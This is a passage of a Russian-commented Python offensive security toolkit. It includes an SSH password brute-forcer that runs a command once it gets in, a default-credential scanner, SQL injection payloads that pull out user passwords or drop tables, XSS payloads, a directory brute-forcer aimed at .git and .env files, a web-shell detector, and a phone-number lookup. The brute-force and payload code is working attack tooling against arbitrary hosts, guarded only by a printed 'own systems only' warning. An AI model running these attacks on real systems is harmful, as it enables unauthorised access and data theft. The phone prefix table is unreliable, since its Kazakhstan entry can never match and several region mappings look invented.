                    print(f"{Colors.GREEN}│ {Colors.CYAN}Часовой пояс: {Colors.WHITE}{result.get('timezone', 'N/A')}{Colors.RESET}")
                    print(f"{Colors.GREEN}│ {Colors.CYAN}Провайдер: {Colors.WHITE}{result.get('isp', 'N/A')}{Colors.RESET}")
                    print(f"{Colors.GREEN}│ {Colors.CYAN}Организация: {Colors.WHITE}{result.get('org', 'N/A')}{Colors.RESET}")
                    print(f"{Colors.GREEN}│ {Colors.CYAN}AS: {Colors.WHITE}{result.get('as', 'N/A')} ({result.get('asname', '')}){Colors.RESET}")
                    print(f"{Colors.GREEN}│ {Colors.CYAN}Reverse DNS: {Colors.WHITE}{result.get('reverse_dns', 'N/A')}{Colors.RESET}")
                    print(f"{Colors.GREEN}│ {Colors.CYAN}Mobile: {Colors.WHITE}{result.get('mobile', False)}{Colors.RESET}")
                    print(f"{Colors.GREEN}│ {Colors.CYAN}Proxy: {Colors.WHITE}{result.get('proxy', False)}{Colors.RESET}")
                    print(f"{Colors.GREEN}│ {Colors.CYAN}Hosting: {Colors.WHITE}{result.get('hosting', False)}{Colors.RESET}")
                    print(f"{Colors.GREEN}└─────────────────────────────────────────{Colors.RESET}")
                else:
                    print(f"{Colors.RED}[!] Не удалось получить данные{Colors.RESET}")
            else:
                print(f"{Colors.RED}[!] Требуется requests: pip install requests{Colors.RESET}")
        
        except Exception as e:
            print(f"{Colors.RED}[!] Ошибка GeoIP: {e}{Colors.RESET}")
        
        self.results.append(result)
        return result
    
    def http_analyzer(self, url: str) -> Dict:
        """Модуль 13: HTTP-анализатор"""
        print(f"\n{Colors.CYAN}[*] HTTP-анализ: {url}{Colors.RESET}")
        
        result = {
            'url': url,
            'headers': {},
            'technologies': [],
            'security_issues': [],
            'timestamp': Utils.get_timestamp()
        }
        
        try:
            import requests
            from urllib.parse import urlparse
            
            if not url.startswith('http'):
                url = f'http://{url}'
            
            response = requests.get(url, timeout=10, verify=False, allow_redirects=True)
            
            # Анализ заголовков
            print(f"\n{Colors.BOLD}{Colors.GREEN}[ЗАГОЛОВКИ ОТВЕТА]{Colors.RESET}")
            for header, value in response.headers.items():
                result['headers'][header] = value
                print(f"{Colors.CYAN}{header}: {Colors.WHITE}{value}{Colors.RESET}")
            
            # Определение технологий
            print(f"\n{Colors.BOLD}{Colors.GREEN}[ОПРЕДЕЛЕНИЕ ТЕХНОЛОГИЙ]{Colors.RESET}")
            
            server = response.headers.get('Server', '')
            powered_by = response.headers.get('X-Powered-By', '')
            
            if server:
                print(f"{Colors.GREEN}[+] Web Server: {server}{Colors.RESET}")
                result['technologies'].append(f'Server: {server}')
            
            if powered_by:
                print(f"{Colors.GREEN}[+] Powered By: {powered_by}{Colors.RESET}")
                result['technologies'].append(f'Powered By: {powered_by}')
            
            # Проверка security заголовков
            print(f"\n{Colors.BOLD}{Colors.YELLOW}[ПРОВЕРКА БЕЗОПАСНОСТИ]{Colors.RESET}")
            
            security_headers = {
                'X-Frame-Options': 'Защита от кликджекинга',
                'X-Content-Type-Options': 'Защита от MIME sniffing',
                'Content-Security-Policy': 'Политика безопасности контента',
                'Strict-Transport-Security': 'Принудительный HTTPS',
                'X-XSS-Protection': 'Защита от XSS',
                'Referrer-Policy': 'Политика Referrer',
                'Permissions-Policy': 'Политика разрешений'
            }
            
            for header, description in security_headers.items():
                if header in response.headers:
                    print(f"{Colors.GREEN}[+] {header}: {response.headers[header]}{Colors.RESET}")
                else:
                    issue = {'header': header, 'description': description, 'risk': 'Medium'}
                    result['security_issues'].append(issue)
                    print(f"{Colors.YELLOW}[!] Отсутствует: {header} ({description}){Colors.RESET}")
            
            # Проверка cookies
            print(f"\n{Colors.BOLD}{Colors.GREEN}[COOKIES]{Colors.RESET}")
            if response.cookies:
                for cookie in response.cookies:
                    secure = 'Secure' if cookie.secure else 'Not Secure'
                    httponly = 'HttpOnly' if cookie.has_nonstandard_attr('HttpOnly') else 'Not HttpOnly'
                    color = Colors.GREEN if cookie.secure else Colors.YELLOW
                    print(f"{color}[+] {cookie.name}: {secure}, {httponly}{Colors.RESET}")
            else:
                print(f"{Colors.GRAY}[-] Нет cookies{Colors.RESET}")
        
        except Exception as e:
            print(f"{Colors.RED}[!] Ошибка: {e}{Colors.RESET}")
        
        self.results.append(result)
        return result

# ============================================================
# МОДУЛЬ 14-20: ТЕСТИРОВАНИЕ БЕЗОПАСНОСТИ И АУДИТ
# ============================================================

class SecurityTester:
    def __init__(self, target: str = None):
        self.target = target
        self.results = []
    
    def set_target(self, target: str):
        self.target = target
    
    def vulnerability_scan(self, target: str = None) -> List[Dict]:
        """Модуль 14: Сканер уязвимостей (не-эксплуатационный)"""
        if target: self.target = target
        
        print(f"\n{Colors.CYAN}[*] Сканирование уязвимостей: {self.target}{Colors.RESET}")
        
        vulns = []
        
        try:
            import requests
            
            for scheme in ['http', 'https']:
                try:
                    url = f'{scheme}://{self.target}'
                    response = requests.get(url, timeout=5, verify=False)
                    
                    print(f"\n{Colors.BOLD}{Colors.GREEN}[{scheme.upper()} — ПРОВЕРКА]{Colors.RESET}")
                    
                    headers = response.headers
                    
                    # Проверка security заголовков
                    security_checks = {
                        'X-Frame-Options': 'High',
                        'Content-Security-Policy': 'High',
                        'Strict-Transport-Security': 'High',
                        'X-Content-Type-Options': 'Medium',
                        'X-XSS-Protection': 'Medium',
                        'Referrer-Policy': 'Low'
                    }
                    
                    for header, risk in security_checks.items():
                        if header not in headers:
                            vuln = {
                                'type': 'Missing Security Header',
                                'header': header,
                                'risk': risk,
                                'target': self.target,
                                'timestamp': Utils.get_timestamp()
                            }
                            vulns.append(vuln)
                            color = Colors.RED if risk == 'High' else Colors.YELLOW
                            print(f"{color}[!] Отсутствует: {header} (Риск: {risk}){Colors.RESET}")
                    
                    # Проверка версии сервера
                    server = headers.get('Server', '')
                    if server:
                        version_match = re.search(r'[\d.]+', server)
                        if version_match:
                            version = version_match.group()
                            print(f"{Colors.CYAN}[*] Версия сервера: {server}{Colors.RESET}")
                            
                            # Проверка на устаревшие версии
                            if 'apache/2.2' in server.lower():
                                vulns.append({'type': 'Outdated Software', 'detail': server, 'risk': 'Critical'})
                                print(f"{Colors.RED}[!] УСТАРЕВШИЙ Apache 2.2!{Colors.RESET}")
                            elif 'apache/2.4.49' in server.lower() or 'apache/2.4.50' in server.lower():
                                vulns.append({'type': 'Known CVE', 'detail': 'CVE-2021-41773 Path Traversal', 'risk': 'Critical'})
                                print(f"{Colors.RED}[!] Уязвимый Apache! CVE-2021-41773{Colors.RESET}")
                            elif 'nginx/1.16' in server.lower():
                                vulns.append({'type': 'Outdated Software', 'detail': server, 'risk': 'High'})
                                print(f"{Colors.RED}[!] Устаревший Nginx!{Colors.RESET}")
                    
                    break  # Проверяем только один scheme
                    
                except requests.exceptions.ConnectionError:
                    continue
                except requests.exceptions.SSLError:
                    continue
                except:
                    continue
        
        except Exception as e:
            print(f"{Colors.RED}[!] Ошибка: {e}{Colors.RESET}")
        
        self.results.extend(vulns)
        return vulns
    
    def ssh_bruteforce(self, target: str = None, port: int = 22, username: str = 'root',
                      passwords: List[str] = None) -> Dict:
        """Модуль 15: SSH брутфорс"""
        if target: self.target = target
        
        print(f"\n{Colors.YELLOW}[!] ⚠️ SSH БРУТФОРС — ТОЛЬКО ДЛЯ СВОИХ СИСТЕМ!{Colors.RESET}")
        print(f"{Colors.CYAN}[*] Цель: {self.target}:{port} | Пользователь: {username}{Colors.RESET}")
        
        if passwords is None:
            passwords = [
                'root', 'admin', 'password', '123456', 'toor', 'default',
                'ubuntu', 'changeme', 'password123', 'admin123', 'root123',
                'P@ssw0rd', 'qwerty', 'letmein', 'welcome', 'test', 'guest'
            ]
        
        result = {
            'target': self.target,
            'port': port,
            'username': username,
            'found': False,
            'attempts': 0,
            'timestamp': Utils.get_timestamp()
        }
        
        if not Config.HAS_PARAMIKO:
            print(f"{Colors.RED}[!] Требуется paramiko: pip install paramiko{Colors.RESET}")
            return result
        
        try:
            import paramiko
            
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            
            print(f"{Colors.GRAY}[*] Перебор {len(passwords)} паролей...{Colors.RESET}")
            
            for i, password in enumerate(passwords, 1):
                result['attempts'] = i
                
                try:
                    client.connect(
                        self.target, port=port, username=username,
                        password=password, timeout=5, 
                        allow_agent=False, look_for_keys=False
                    )
                    
                    result['found'] = True
                    result['password'] = password
                    
                    print(f"{Colors.BRIGHT_GREEN}[+] ✅ ПАРОЛЬ НАЙДЕН: {password}{Colors.RESET}")
                    
                    # Выполнение команды для проверки
                    try:
                        stdin, stdout, stderr = client.exec_command('uname -a 2>/dev/null || ver')
                        system_info = stdout.read().decode('utf-8', errors='ignore').strip()
                        if system_info:
                            result['system_info'] = system_info
                            print(f"{Colors.CYAN}[+] Система: {system_info}{Colors.RESET}")
                    except:
                        pass
                    
                    client.close()
                    break
                
                except paramiko.AuthenticationException:
                    print(f"{Colors.GRAY}[-] [{i}/{len(passwords)}] {password} — неверный{Colors.RESET}")
                except paramiko.SSHException:
                    print(f"{Colors.YELLOW}[!] SSH ошибка, пробуем дальше...{Colors.RESET}")
                except Exception as e:
                    print(f"{Colors.RED}[!] Ошибка подключения: {e}{Colors.RESET}")
                    break
        
        except Exception as e:
            print(f"{Colors.RED}[!] Ошибка: {e}{Colors.RESET}")
        
        self.results.append(result)
        return result
    
    def weak_password_scan(self, target: str = None) -> List[Dict]:
        """Модуль 17: Сканер слабых паролей на сетевых устройствах"""
        if target: self.target = target
        
        print(f"\n{Colors.CYAN}[*] Сканер слабых паролей: {self.target}{Colors.RESET}")
        
        weak_creds = []
        
        # Стандартные пары логин/пароль для сетевых устройств
        default_creds = [
            ('admin', 'admin'),
            ('admin', 'admin123'),
            ('admin', 'password'),
            ('admin', '1234'),
            ('admin', ''),
            ('root', 'root'),
            ('root', 'toor'),
            ('user', 'user'),
            ('guest', 'guest'),
            ('admin', 'default'),
            ('cisco', 'cisco'),
            ('admin', 'cisco'),
            ('admin', '123456'),
            ('admin', 'changeme')
        ]
        
        # Проверка через HTTP (веб-интерфейсы)
        for username, password in default_creds:
            try:
                if Config.HAS_REQUESTS:
                    import requests
                    
                    # Пробуем HTTP Basic Auth
                    for scheme in ['http', 'https']:
                        url = f'{scheme}://{self.target}'
                        try:
                            response = requests.get(
                                url, timeout=3, verify=False,
                                auth=(username, password)
                            )
                            
                            if response.status_code == 200:
                                found = {
                                    'target': self.target,
                                    'username': username,
                                    'password': password,
                                    'protocol': 'HTTP',
                                    'timestamp': Utils.get_timestamp()
                                }
                                weak_creds.append(found)
                                print(f"{Colors.RED}[!] ⚠️ НАЙДЕН СЛАБЫЙ ПАРОЛЬ: {username}:{password}{Colors.RESET}")
                                break
                        except:
                            continue
            except:
                pass
        
        if not weak_creds:
            print(f"{Colors.GREEN}[+] Слабые пароли не найдены{Colors.RESET}")
        
        self.results.extend(weak_creds)
        return weak_creds
    
    def sql_injection_test(self, url: str) -> List[Dict]:
        """Модуль 28: SQL Injection Tester"""
        print(f"\n{Colors.CYAN}[*] SQL Injection тест: {url}{Colors.RESET}")
        
        findings = []
        
        payloads = [
            ("'", "Одиночная кавычка"),
            ("''", "Двойная кавычка"),
            ("' OR '1'='1", "OR 1=1"),
            ("' OR '1'='1'--", "OR 1=1 с комментарием"),
            ("' OR '1'='1'#", "OR 1=1 с #"),
            ('" OR "1"="1', "Двойная кавычка OR"),
            ("' UNION SELECT NULL--", "UNION SELECT NULL"),
            ("' UNION SELECT NULL,NULL--", "UNION SELECT NULL,NULL"),
            ("' UNION SELECT NULL,NULL,NULL--", "UNION SELECT NULL,NULL,NULL"),
            ("' AND 1=1--", "AND 1=1"),
            ("' AND 1=2--", "AND 1=2 (проверка разницы)"),
            ("'; DROP TABLE test--", "DROP TABLE (не выполнится)"),
            ("1' ORDER BY 1--", "ORDER BY 1"),
            ("1' ORDER BY 100--", "ORDER BY 100 (проверка колонок)"),
            ("' UNION SELECT username,password FROM users--", "UNION SELECT users")
        ]
        
        sql_error_patterns = [
            'SQL syntax', 'mysql_fetch', 'mysqli_fetch', 'ORA-[0-9]{4,5}',
            'PostgreSQL', 'SQLite', 'sqlite3', 'Microsoft OLE DB',
            'ODBC Driver', 'Unclosed quotation mark', 'You have an error in your SQL',
            'Warning: mysql', 'Warning: mysqli', 'PDOException', 'SQLSTATE',
            'syntax error', 'unexpected token', 'division by zero'
        ]
        
        if Config.HAS_REQUESTS:
            import requests
            
            for payload, description in payloads:
                test_url = f"{url}{payload}"
                
                try:
                    response = requests.get(test_url, timeout=10, verify=False)
                    
                    for pattern in sql_error_patterns:
                        if re.search(pattern, response.text, re.IGNORECASE):
                            finding = {
                                'url': url,
                                'payload': payload,
                                'description': description,
                                'error_pattern': pattern,
                                'risk': 'CRITICAL',
                                'timestamp': Utils.get_timestamp()
                            }
                            findings.append(finding)
                            print(f"{Colors.RED}[!] ⚠️ SQLi ОБНАРУЖЕН: {description}{Colors.RESET}")
                            print(f"{Colors.RED}    Payload: {payload}{Colors.RESET}")
                            print(f"{Colors.RED}    Паттерн: {pattern}{Colors.RESET}")
                            break
                    
                    # Проверка на разницу в размерах ответа (boolean-based)
                    if len(findings) == 0 and payload in ["' AND 1=1--", "' AND 1=2--"]:
                        if 'baseline_size' not in locals():
                            baseline_size = len(response.content)
                        else:
                            size_diff = abs(len(response.content) - baseline_size)
                            if size_diff > 100:
                                finding = {
                                    'url': url,
                                    'payload': payload,
                                    'description': 'Boolean-based SQLi (разница в размерах)',
                                    'risk': 'HIGH',
                                    'timestamp': Utils.get_timestamp()
                                }
                                findings.append(finding)
                                print(f"{Colors.YELLOW}[!] Возможен boolean-based SQLi (разница {size_diff} байт){Colors.RESET}")
                    
                    baseline_size = len(response.content)
                
                except Exception as e:
                    pass
        
        if not findings:
            print(f"{Colors.GREEN}[+] SQL инъекции не обнаружены{Colors.RESET}")
        else:
            print(f"\n{Colors.RED}[!] Найдено SQLi: {len(findings)}{Colors.RESET}")
        
        self.results.extend(findings)
        return findings
    
    def xss_scanner(self, url: str) -> List[Dict]:
        """Модуль 29: XSS Scanner"""
        print(f"\n{Colors.CYAN}[*] XSS сканирование: {url}{Colors.RESET}")
        
        findings = []
        
        xss_payloads = [
            '<script>alert(1)</script>',
            '<script>alert("XSS")</script>',
            '"><script>alert(1)</script>',
            '"><img src=x onerror=alert(1)>',
            "<img src=x onerror=alert('XSS')>",
            '<svg/onload=alert(1)>',
            '"><svg/onload=alert(1)>',
            "'><script>alert(1)</script>",
            'javascript:alert(1)',
            '"><body onload=alert(1)>',
            '<iframe src="javascript:alert(1)">',
            '"><input autofocus onfocus=alert(1)>',
            '<details open ontoggle=alert(1)>'
        ]
        
        if Config.HAS_REQUESTS:
            import requests
            from urllib.parse import urlencode
            
            for payload in xss_payloads:
                test_url = f"{url}{urllib.parse.quote(payload)}"
                
                try:
                    response = requests.get(test_url, timeout=10, verify=False)
                    
                    # Проверка: payload отражён в ответе без санитизации
                    if payload in response.text:
                        finding = {
                            'url': url,
                            'payload': payload,
                            'reflected': True,
                            'risk': 'HIGH',
                            'timestamp': Utils.get_timestamp()
                        }
                        findings.append(finding)
                        print(f"{Colors.RED}[!] ⚠️ XSS ОБНАРУЖЕН: {payload[:50]}...{Colors.RESET}")
                    
                    # Проверка на частичное отражение
                    elif payload.split('>')[0] in response.text and '<script>' in payload:
                        finding = {
                            'url': url,
                            'payload': payload,
                            'reflected': 'partial',
                            'risk': 'MEDIUM',
                            'timestamp': Utils.get_timestamp()
                        }
                        findings.append(finding)
                        print(f"{Colors.YELLOW}[!] Частичное отражение: {payload[:50]}...{Colors.RESET}")
                
                except Exception:
                    pass
        
        if not findings:
            print(f"{Colors.GREEN}[+] XSS не обнаружен{Colors.RESET}")
        else:
            print(f"\n{Colors.RED}[!] Найдено XSS: {len(findings)}{Colors.RESET}")
        
        self.results.extend(findings)
        return findings
    
    def directory_bruteforce(self, base_url: str, wordlist: List[str] = None) -> List[Dict]:
        """Модуль 31: Directory Bruteforcer"""
        print(f"\n{Colors.CYAN}[*] Перебор директорий: {base_url}{Colors.RESET}")
        
        if wordlist is None:
            wordlist = [
                'admin', 'administrator', 'login', 'signin', 'backup', 'backups',
                'config', 'configuration', 'test', 'testing', 'dev', 'development',
                'api', 'api/v1', 'api/v2', 'uploads', 'upload', 'images', 'img',
                'css', 'js', 'javascript', 'robots.txt', 'sitemap.xml',
                '.git', '.git/config', '.env', '.env.local', '.htaccess',
                'phpmyadmin', 'pma', 'wp-admin', 'wp-content', 'wp-includes',
                'dashboard', 'panel', 'controlpanel', 'cpanel', 'webadmin',
                'old', 'new', 'temp', 'tmp', 'files', 'downloads', 'download',
                'docs', 'documentation', 'readme', 'README.txt', 'changelog',
                'install', 'installation', 'setup', 'db', 'database',
                'sql', 'mysql', 'phpinfo.php', 'info.php', 'test.php',
                'server-status', 'server-info', 'status', 'health',
                'actuator', 'metrics', 'console', 'swagger', 'graphql'
            ]
        
        if not base_url.startswith('http'):
            base_url = f'http://{base_url}'
        
        found = []
        
        if Config.HAS_REQUESTS:
            import requests
            
            print(f"{Colors.GRAY}[*] Перебор {len(wordlist)} путей...{Colors.RESET}")
            print(f"{Colors.GRAY}[*] Асинхронный режим для скорости{Colors.RESET}")
            
            async def check_path(directory):
                url = f"{base_url.rstrip('/')}/{directory}"
                
                try:
                    async with aiohttp.ClientSession() as session:
                        async with session.get(url, timeout=aiohttp.ClientTimeout(total=5),
                                              allow_redirects=False) as response:
                            if response.status in [200, 301, 302, 307, 308, 401, 403]:
                                size = len(await response.read())
                                
                                found.append({
                                    'url': url,
                                    'status': response.status,
                                    'size': size,
                                    'timestamp': Utils.get_timestamp()
                                })
                                
                                status_color = Colors.GREEN if response.status == 200 else Colors.YELLOW
                                print(f"{status_color}[+] {url} → {response.status} ({size} байт){Colors.RESET}")
                except:
                    pass
            
            async def run():
                tasks = [check_path(d) for d in wordlist]
                await asyncio.gather(*tasks)
            
            asyncio.run(run())
        
        print(f"\n{Colors.GREEN}[+] Найдено путей: {len(found)}{Colors.RESET}")
        
        self.results.extend(found)
        return found
    
    def backdoor_detector(self, target: str = None) -> List[Dict]:
        """Модуль 32: Backdoor Detector — поиск веб-шеллов"""
        if target: self.target = target
        
        print(f"\n{Colors.CYAN}[*] Поиск бэкдоров: {self.target}{Colors.RESET}")
        
        backdoors = []
        
        # Известные имена веб-шеллов
        shell_names = [
            'shell.php', 'cmd.php', 'c99.php', 'r57.php', 'wso.php',
            'b374k.php', 'webshell.php', 'backdoor.php', 'evil.php',
            'uploader.php', 'exploit.php', 'pwn.php', 'hack.php',
            '1.php', 'a.php', 'x.php', 'test_shell.php', 'shell.asp',
            'cmd.asp', 'shell.aspx', 'cmd.aspx', 'shell.jsp', 'cmd.jsp',
            'shell.py', 'shell.pl', 'shell.cgi', 'shell.sh'
        ]
        
        if Config.HAS_REQUESTS:
            import requests
            
            for scheme in ['http', 'https']:
                for shell_name in shell_names:
                    url = f'{scheme}://{self.target}/{shell_name}'
                    
                    try:
                        response = requests.get(url, timeout=3, verify=False)
                        
                        if response.status_code == 200:
                            # Проверка на признаки шелла
                            shell_indicators = [
                                'exec', 'shell_exec', 'system', 'passthru',
                                'eval', 'base64_decode', 'cmd.exe', '/bin/sh'
                            ]
                            
                            content = response.text.lower()
                            if any(indicator in content for indicator in shell_indicators):
                                backdoors.append({
                                    'url': url,
                                    'type': 'Web Shell',
                                    'name': shell_name,
                                    'timestamp': Utils.get_timestamp()
                                })
                                print(f"{Colors.RED}[!] ⚠️ ОБНАРУЖЕН ВЕБ-ШЕЛЛ: {url}{Colors.RESET}")
                    except:
                        continue
        
        if not backdoors:
            print(f"{Colors.GREEN}[+] Бэкдоры не обнаружены{Colors.RESET}")
        
        self.results.extend(backdoors)
        return backdoors
    
    def generate_report(self, results: List[Dict] = None, format_type: str = 'html') -> str:
        """Модуль 20: Генератор отчётов"""
        if results is None:
            results = self.results
        
        print(f"\n{Colors.CYAN}[*] Генерация отчёта ({format_type.upper()})...{Colors.RESET}")
        
        if not results:
            print(f"{Colors.YELLOW}[!] Нет данных для отчёта{Colors.RESET}")
            return ''
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        
        if format_type == 'json':
            filepath = Utils.save_json(results, f"report_{timestamp}.json")
            print(f"{Colors.GREEN}[+] JSON отчёт: {filepath}{Colors.RESET}")
            return filepath
        
        elif format_type == 'csv':
            filepath = Utils.save_csv(results, f"report_{timestamp}.csv")
            print(f"{Colors.GREEN}[+] CSV отчёт: {filepath}{Colors.RESET}")
            return filepath
        
        elif format_type == 'html':
            html = f"""
<!DOCTYPE html>
<html lang="ru">
<head>
    <meta charset="UTF-8">
    <title>ArchNet Report — {timestamp}</title>
    <style>
        body {{ font-family: 'Segoe UI', sans-serif; background: #0a0a0a; color: #e0e0e0; padding: 20px; }}
        h1 {{ color: #e94560; text-align: center; }}
        table {{ width: 100%; border-collapse: collapse; margin-top: 20px; }}
        th, td {{ padding: 12px; text-align: left; border-bottom: 1px solid #333; }}
        th {{ background: #1a1a2e; color: #e94560; }}
        tr:hover {{ background: #1a1a2e; }}
        .risk-critical {{ color: #ff0000; font-weight: bold; }}
        .risk-high {{ color: #ff6600; }}
        .risk-medium {{ color: #ffcc00; }}
        .risk-low {{ color: #00ff00; }}
    </style>
</head>
<body>
    <h1>🛡️ ArchNet Security Report</h1>
    <p>Сгенерировано: {Utils.get_timestamp()}</p>
    <p>Всего записей: {len(results)}</p>
    <table>
        <tr>
            <th>#</th>
            <th>Тип</th>
            <th>Детали</th>
            <th>Риск</th>
            <th>Время</th>
        </tr>
"""
            for i, result in enumerate(results, 1):
                risk = result.get('risk', 'N/A')
                risk_class = f'risk-{risk.lower()}' if risk in ['Critical', 'High', 'Medium', 'Low'] else ''
                
                details = result.get('detail', result.get('value', result.get('target', result.get('url', ''))))
                result_type = result.get('type', 'Unknown')
                timestamp_val = result.get('timestamp', 'N/A')
                
                html += f"""
        <tr>
            <td>{i}</td>
            <td>{result_type}</td>
            <td>{details}</td>
            <td class="{risk_class}">{risk}</td>
            <td>{timestamp_val}</td>
        </tr>
"""
            
            html += """
    </table>
</body>
</html>
"""
            filepath = Utils.save_html(html, f"report_{timestamp}.html")
            print(f"{Colors.GREEN}[+] HTML отчёт: {filepath}{Colors.RESET}")
            return filepath
        
        return ''

# ============================================================
# МОДУЛЬ 90-93: OSINT
# ============================================================

class OSINT:
    def __init__(self):
        self.results = []
    
    def phone_lookup(self, phone: str) -> Dict:
        """Модуль 90: OSINT по номеру телефона"""
        print(f"\n{Colors.MAGENTA}[*] OSINT: Пробив номера {phone}{Colors.RESET}")
        
        result = {'phone': phone, 'timestamp': Utils.get_timestamp()}
        
        # Очистка номера
        clean = re.sub(r'[\s\-()]', '', phone)
        
        # База кодов стран и операторов
        countries = {
            '+7': {
                'name': 'Россия',
                'prefixes': {
                    '900': ('Москва и область', 'МТС'),
                    '901': ('Санкт-Петербург', 'МТС'),
                    '902': ('Уральский ФО', 'МТС'),
                    '903': ('Москва и область', 'Билайн'),
                    '904': ('Сибирский ФО', 'Билайн'),
                    '905': ('Москва и область', 'МегаФон'),
                    '906': ('Центральный ФО', 'МегаФон'),
                    '908': ('Южный ФО', 'МегаФон'),
                    '909': ('Москва и область', 'Tele2'),
                    '910': ('Центральный ФО', 'Tele2'),
                    '911': ('Москва и область', 'МТС'),
                    '912': ('Уральский ФО', 'МегаФон'),
                    '913': ('Сибирский ФО', 'МТС'),
                    '914': ('Дальневосточный ФО', 'Билайн'),
                    '915': ('Москва и область', 'МегаФон'),
                    '916': ('Москва и область', 'МТС'),
                    '917': ('Поволжье', 'МегаФон'),
                    '918': ('Южный ФО', 'МТС'),
                    '919': ('Центральный ФО', 'Билайн'),
                    '920': ('Северо-Западный ФО', 'Билайн'),
                    '921': ('Санкт-Петербург', 'МегаФон'),
                    '922': ('Уральский ФО', 'Билайн'),
                    '923': ('Сибирский ФО', 'Tele2'),
                    '924': ('Дальневосточный ФО', 'МТС'),
                    '925': ('Москва и область', 'Билайн'),
                    '926': ('Москва и область', 'МТС'),
                    '927': ('Поволжье', 'МегаФон'),
                    '928': ('Южный ФО', 'Билайн'),
                    '929': ('Москва и область', 'Tele2'),
                    '930': ('Центральный ФО', 'Tele2'),
                    '931': ('Северо-Западный ФО', 'Tele2'),
                    '932': ('Уральский ФО', 'Tele2'),
                    '933': ('Сибирский ФО', 'Tele2'),
                    '934': ('Дальневосточный ФО', 'Tele2'),
                    '935': ('Москва и область', 'МегаФон'),
                    '936': ('Северный Кавказ', 'МегаФон'),
                    '937': ('Поволжье', 'Tele2'),
                    '938': ('Южный ФО', 'Tele2'),
                    '939': ('Москва и область', 'МТС'),
                    '940': ('Северо-Западный ФО', 'МТС'),
                    '941': ('Уральский ФО', 'МТС'),
                    '942': ('Сибирский ФО', 'МТС'),
                    '943': ('Дальневосточный ФО', 'МТС'),
                    '944': ('Центральный ФО', 'МегаФон'),
                    '945': ('Москва и область', 'Билайн'),
                    '946': ('Санкт-Петербург', 'Билайн'),
                    '947': ('Поволжье', 'Билайн'),
                    '948': ('Южный ФО', 'Билайн'),
                    '949': ('Уральский ФО', 'Билайн'),
                    '950': ('Сибирский ФО', 'Билайн'),
                    '951': ('Дальневосточный ФО', 'Билайн'),
                    '952': ('Северо-Западный ФО', 'Tele2'),
                    '953': ('Центральный ФО', 'Tele2'),
                    '954': ('Северный Кавказ', 'Tele2'),
                    '955': ('Поволжье', 'Tele2'),
                    '956': ('Уральский ФО', 'Tele2'),
                    '957': ('Сибирский ФО', 'Tele2'),
                    '958': ('Дальневосточный ФО', 'Tele2'),
                    '959': ('Москва и область', 'Tele2'),
                    '960': ('Центральный ФО', 'МегаФон'),
                    '961': ('Поволжье', 'МТС'),
                    '962': ('Южный ФО', 'МТС'),
                    '963': ('Уральский ФО', 'МТС'),
                    '964': ('Сибирский ФО', 'МТС'),
                    '965': ('Дальневосточный ФО', 'МТС'),
                    '966': ('Москва и область', 'МТС'),
                    '967': ('Санкт-Петербург', 'МТС'),
                    '968': ('Центральный ФО', 'Билайн'),
                    '969': ('Москва и область', 'Билайн'),
                    '970': ('Северо-Западный ФО', 'МегаФон'),
                    '971': ('Уральский ФО', 'МегаФон'),
                    '972': ('Сибирский ФО', 'МегаФон'),
                    '973': ('Дальневосточный ФО', 'МегаФон'),
                    '974': ('Поволжье', 'МегаФон'),
                    '975': ('Южный ФО', 'МегаФон'),
                    '976': ('Центральный ФО', 'МТС'),
                    '977': ('Москва и область', 'МТС'),
                    '978': ('Санкт-Петербург', 'МТС'),
                    '979': ('Уральский ФО', 'МТС'),
                    '980': ('Сибирский ФО', 'МТС'),
                    '981': ('Дальневосточный ФО', 'МТС'),
                    '982': ('Поволжье', 'МТС'),
                    '983': ('Южный ФО', 'МТС'),
                    '984': ('Северо-Западный ФО', 'Билайн'),
                    '985': ('Москва и область', 'Билайн'),
                    '986': ('Центральный ФО', 'Билайн'),
                    '987': ('Поволжье', 'Билайн'),
                    '988': ('Южный ФО', 'Билайн'),
                    '989': ('Уральский ФО', 'Билайн'),
                    '990': ('Сибирский ФО', 'Билайн'),
                    '991': ('Дальневосточный ФО', 'Билайн'),
                    '992': ('Северо-Западный ФО', 'МТС'),
                    '993': ('Центральный ФО', 'МТС'),
                    '994': ('Поволжье', 'МТС'),
                    '995': ('Южный ФО', 'МТС'),
                    '996': ('Уральский ФО', 'МТС'),
                    '997': ('Сибирский ФО', 'МТС'),
                    '998': ('Дальневосточный ФО', 'МТС'),
                    '999': ('Москва и область', 'МТС'),
                }
            },
            '+380': {
                'name': 'Украина',
                'prefixes': {
                    '50': ('Киев', 'Vodafone'),
                    '63': ('Киев', 'Lifecell'),
                    '66': ('Киев', 'Vodafone'),
                    '67': ('Киев', 'Киевстар'),
                    '68': ('Киев', 'Киевстар'),
                    '73': ('Киев', 'Lifecell'),
                    '93': ('Киев', 'Lifecell'),
                    '95': ('Киев', 'Vodafone'),
                    '96': ('Киев', 'Киевстар'),
                    '97': ('Киев', 'Киевстар'),
                    '98': ('Киев', 'Киевстар'),
                    '99': ('Киев', 'Vodafone'),
                }
            },
            '+375': {
                'name': 'Беларусь',
                'prefixes': {
                    '25': ('Минск', 'Life'),
                    '29': ('Минск', 'A1'),
                    '33': ('Минск', 'МТС'),
                    '44': ('Минск', 'A1'),
                }
            },
            '+77': {
                'name': 'Казахстан',
                'prefixes': {
                    '700': ('Алматы', 'Beeline'),
                    '701': ('Алматы', 'Beeline'),
                    '702': ('Астана', 'Beeline'),
                    '705': ('Алматы', 'Beeline'),
                    '707': ('Алматы', 'Tele2'),
                    '708': ('Астана', 'Tele2'),
                    '747': ('Алматы', 'Kcell'),
                    '750': ('Алматы', 'Kcell'),
                    '771': ('Алматы', 'Beeline'),
                    '775': ('Алматы', 'Kcell'),
                    '776': ('Астана', 'Kcell'),
                    '777': ('Алматы', 'Beeline'),
                    '778': ('Астана', 'Kcell'),
                }
            }
        }
        
        # Определение страны
        country_found = False
        
        for country_code, info in countries.items():
            code_clean = country_code.replace('+', '')
            if clean.startswith(code_clean):
                result['country'] = info['name']
                country_found = True
                
                local = clean[len(code_clean):]
                
                # Поиск префикса
                if len(local) >= 3:
                    prefix3 = local[:3]
                    prefix2 = local[:2]
                    
                    prefix_info = info['prefixes'].get(prefix3) or info['prefixes'].get(prefix2)
                    
                    if prefix_info:
                        result['region'] = prefix_info[0]
                        result['operator'] = prefix_info[1]
                break
        
        if not country_found:
            # Попытка определить по другим источникам
            result['country'] = 'Не определена'
        
        # Вывод результатов
        print(f"\n{Colors.BOLD}{Colors.MAGENTA}[РЕЗУЛЬТАТ OSINT]{Colors.RESET}")
